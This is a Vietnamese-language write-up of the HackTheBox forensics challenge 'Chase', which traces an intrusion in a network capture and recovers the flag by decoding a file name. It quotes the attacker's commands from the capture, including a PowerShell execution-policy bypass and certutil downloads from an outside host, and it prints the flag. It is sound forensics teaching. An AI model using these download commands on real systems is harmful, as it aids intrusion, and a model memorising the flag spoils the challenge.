---
title: "Chase"
description: "One of our web servers triggered an AV alert, but none of the sysadmins say they were logged onto it. We've taken a network capture before shutting the server..."
pubDate: 2026-03-31
lang: vi
category: writeup
ctf: "HTB Forensics"
difficulty: "Easy"
tags:
  - "Writeup"
  - "Forensics"
  - "HTB"
  - "Easy"
cover: "/images/covers/htb.jpg"
---

### 1. Analysis
* **Given:** a pcapng file named `chase.pcapng`.
* **Description:** One of our web servers triggered an AV alert, but none of the sysadmins say they were logged onto it. We've taken a network capture before shutting the server down to take a clone of the disk. Can you take a look at the PCAP and see if anything is up?
* **Hints:**   
    * Không có gợi ý

### 2. Investigation
#### CHASING A GHOST
Đề cho ta một file pcapng, mở bằng `Wireshark` để kiểm tra.

File này khá nhỏ nên chỉ cần lướt nhanh là đủ thông tin rằng phải xem `TCP stream`. Ở `stream 1`, ta thấy máy gửi một **GET** request để tải netcat: `nc64.exe`

![](/images/posts/chase/2026-03-31_15-54.png)

Mình hơi nghi ngờ file `exe` này nên thử extract ra rồi ném lên `VirusTotal`, tuy bị đánh dấu là chương trình độc hại nhưng đây đúng là `netcat.exe` thật.

![](/images/posts/chase/2026-03-31_15-59.png)

Tại `stream 3`, ta thấy một vài lệnh mà attacker đã chạy trên máy:

![](/images/posts/chase/2026-03-31_16-02.png)

![](/images/posts/chase/2026-03-31_16-02_1.png)

```bash
whoami
ipconfig
powershell -ep bypass -c Invoke-WebRequest -Uri http://22.22.22.7/JBKEE62NIFXF6ODMOUZV6NZTMFGV6URQMNMH2IBA.txt -OutFile c:\users\public\file.txt
certutil -urlcache -split -f http://22.22.22.7/JBKEE62NIFXF6ODMOUZV6NZTMFGV6URQMNMH2IBA.txt c:\users\public\
c:\>
```
Như ta có thể thấy, attacker cố tải cùng một file `JBKEE62NIFXF6ODMOUZV6NZTMFGV6URQMNMH2IBA.txt` từ server về máy local.

Tên file nhìn giống chuỗi base64 nên mình dùng CyberChef decode thử nhưng không ra gì nên mình dùng tiếp recipe `Magic` để xem tên file này là gì:

![](/images/posts/chase/2026-03-26_21-32.png)

## 3. Solution
1. **Kết quả:** Flag là `HTB{MAn_8lu3_73aM_R0cX}`
